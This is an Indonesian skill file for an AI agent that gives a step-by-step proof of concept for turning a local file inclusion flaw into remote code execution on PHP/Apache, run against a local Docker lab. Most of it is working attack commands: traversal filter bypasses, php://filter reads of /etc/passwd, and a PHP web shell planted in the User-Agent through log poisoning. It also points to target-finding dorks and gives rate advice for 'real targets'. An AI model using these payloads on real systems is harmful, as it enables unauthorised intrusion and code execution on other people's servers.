---
name: hx-poc-lfi-ke-rce
description: 'Use when include/LFI baca berkas lalu naik ke RCE via log.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: ["lfi", "path-traversal", "log-poisoning", "php-filter", "rce"]
triggers: ["include parameter bisa dibaca", "php://filter base64", "access log poisoning User-Agent", "traversal ....// bypass"]
dependencies: ["docker", "curl", "base64", "php:8.2-apache"]
metadata:
  hermes:
    category: security
    tags: [lfi, path-traversal, log-poisoning, php-filter, rce]
    related_skills: [hx-poc-sqli-upload-rce, hx-poc-xxe-file-read]
---

# LFI / path traversal → RCE via log poisoning

Parameter yang masuk `include()`/`require()` bisa dipakai membaca berkas di luar webroot, lalu dinaikkan
jadi eksekusi kode dengan menanam PHP ke berkas yang **selalu ditulis server** (access log Apache) lewat
`User-Agent`, dan menyertakan log itu. Bukti sah: keluaran `uid=` dari perintah `id`, bukan sekadar
"include berhasil".

Lingkungan: Docker lokal (`php:8.2-apache`), tanpa dana, tanpa kredensial. Rate limit: tidak ada di lab;
pada target nyata jaga < 5 req/detik agar log poisoning tidak membanjiri berkas log.

## When to use

- Parameter nama berkas/halaman masuk ke `include`, `require`, `include_once`, atau template loader.
- Sanitasi hanya membuang sebagian pola (`str_replace('../','')`, `basename`, blokir `../` tunggal).
- Butuh membuktikan dampak sampai RCE, bukan berhenti di "bisa baca `/etc/passwd`".

Bukan untuk: upload+include (itu `hx-poc-sqli-upload-rce`), SSTI, atau XXE.

## Prasyarat

- Docker + image `php:8.2-apache`; lab `~/.hermes/labs/lfi-lab` (lihat `references/lab-lfi-lab.md`), port `:8883`.
- `curl`, `base64`, dan akses `docker exec` untuk memeriksa/mengosongkan log.
- Tahu lokasi log dari konfigurasi Apache target (`grep -r CustomLog /etc/apache2/`), bukan menebak.

## Prosedur

1. Rekam baseline dan konfirmasi parameter benar-benar disertakan:
```bash
curl -s -m 10 "http://127.0.0.1:8883/?page=home.php"
```
2. Uji traversal naif; catat pesan `include(...)` untuk melihat path yang benar-benar dipakai (di lab ini gagal karena `../` dibuang):
```bash
curl -s -m 10 "http://127.0.0.1:8883/?page=../etc/passwd" | grep -oE 'include\([^)]*\)'
```
3. Ganti tiap `../` dengan `....//` (setelah `str_replace('../','')` sisa `../`), tambah kedalaman sampai akar:
```bash
curl -s -m 10 "http://127.0.0.1:8883/?page=....//....//....//....//etc/passwd" | head -2
curl -s -m 10 "http://127.0.0.1:8883/?page=....//....//....//....//etc/hostname"
```
4. Baca berkas yang tidak boleh terbaca (rahasia lokal) untuk mengukur dampak:
```bash
curl -s -m 10 "http://127.0.0.1:8883/?page=rahasia/seeder.txt"
```
5. Bila sumber PHP ikut ter-eksekusi dan mengotori keluaran, baca sebagai base64 lewat wrapper filter:
```bash
curl -s -m 10 "http://127.0.0.1:8883/?page=php://filter/convert.base64-encode/resource=....//....//....//....//etc/passwd" | base64 -d | head -2
```
6. Pastikan log ditulis ke berkas nyata (bukan `/dev/stdout`), lalu **kosongkan** agar hitungan bersih:
```bash
docker exec lfi-lab sh -c 'grep -n CustomLog /etc/apache2/sites-enabled/000-default.conf; : > /var/log/apache2/lab-access.log'
```
7. Kontrol negatif: sertakan log sebelum poisoning, `uid=` harus 0:
```bash
curl -s -m 10 "http://127.0.0.1:8883/?page=....//....//....//....//var/log/apache2/lab-access.log" | grep -c 'uid='
```
8. Tanam PHP di `User-Agent` (kutip **tunggal** di dalam payload), lalu sertakan log:
```bash
curl -s -m 10 -A "<?php echo 'UID:';system('id');exit;?>" "http://127.0.0.1:8883/?page=home.php" -o /dev/null
curl -s -m 10 "http://127.0.0.1:8883/?page=....//....//....//....//var/log/apache2/lab-access.log" | grep -oE 'uid=[0-9]+\([a-z-]+\)'
```
9. Naikkan ke shell perintah generik (parameter lain sebagai `$_GET['c']`), buktikan dua perintah berbeda:
```bash
docker exec lfi-lab sh -c ': > /var/log/apache2/lab-access.log'
curl -s -m 10 -A "<?php echo shell_exec(\$_GET['c']);?>" "http://127.0.0.1:8883/?page=home.php" -o /dev/null
curl -s -m 10 "http://127.0.0.1:8883/?page=....//....//....//....//var/log/apache2/lab-access.log&c=id" | grep -oE 'uid=[0-9]+\([a-z-]+\)'
```
10. Simpan bukti berurutan (baseline → traversal → bypass → filter → uid) apa adanya; matikan lab:
```bash
docker rm -f lfi-lab
```

## Kriteria bukti

- `?page=../etc/passwd` **gagal** (atau path aneh) tetapi `....//....//....//....//etc/passwd` mengembalikan baris `root:x:0:0`.
- Berkas rahasia non-webroot (`/etc/hostname`, seeder lokal) ikut terbaca.
- `php://filter/convert.base64-encode` menghasilkan base64 yang bila di-decode memuat isi berkas (bukti wrapper, bukan traversal).
- Setelah poisoning `User-Agent`, permintaan ke log menghasilkan `uid=<n>(www-data)` — eksekusi kode nyata.
- Kontrol negatif: include log **sebelum** poisoning menghasilkan 0 `uid=`.

## Jebakan

- Sanitasi `str_replace('../','')` sekali jalan: `....//` lolos jadi `../`; tanpa kedalaman cukup (dari `/var/www/html` perlu 3 tingkat) hasilnya "No such file".
- `include` pada symlink `/dev/stdout` (default image) **menggantung**; arahkan `CustomLog` ke berkas biasa.
- `CustomLog` di vhost menimpa `CustomLog` global — patch `sites-enabled/000-default.conf`, bukan hanya `apache2.conf`.
- Apache meng-escape kutip ganda di log (`\"`), sehingga `system("id")` jadi parse error; pakai kutip tunggal atau backtick.
- `exit`/`die` di payload menghentikan seluruh skrip: baris log setelahnya tak pernah dieksekusi — kosongkan log tiap varian.
- Log format tanpa `%{User-Agent}i` membuat poisoning mustahil; cek `LogFormat` dulu.
- `allow_url_include=Off` (default 8.2) mematikan `data://`/`http://`; `php://filter` tetap jalan.
- `php://filter/convert.base64-encode` setara `base64_encode()` dan menerima opsi `line-length`; decode hasilnya sebelum dibandingkan dengan `cat`.

## Verifikasi

- Ulangi langkah 8 dua kali dengan log dikosongkan; `uid=33(www-data)` harus muncul konsisten.
- Jalankan langkah 7 sebelum poisoning: hitungan `uid=` wajib `0` (kontrol negatif).
- Bandingkan `wc -c` log sebelum/sesudah request poisoning; harus bertambah (bukti UA benar-benar tercatat).
- Cocokkan keluaran `id` dengan `docker exec lfi-lab id www-data` — UID/GID harus sama.
- Pastikan pembacaan `/etc/passwd` lewat wrapper menghasilkan byte identik dengan `docker exec lfi-lab cat /etc/passwd`.

## Rujukan

- `references/lab-lfi-lab.md` — lab lengkap, konfigurasi log, pembersihan.
- `references/dorks.md` — pencarian parameter rentan (≤25 baris).
- `verification.md` — keluaran asli seluruh rantai bukti.
- `provenance.md` — sumber PayloadsAllTheThings (MIT) + perubahan.

## Sumber diperiksa

- `https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion` — WSTG LFI: definisi, null byte, dan PHP wrapper sebagai jalur baca (dibuka 2026-12-21).
- `https://www.php.net/manual/en/filters.convert.php` — `convert.base64-encode`/`-decode` setara `base64_encode`/`base64_decode`, opsi `line-length` (dibuka 2026-12-21).
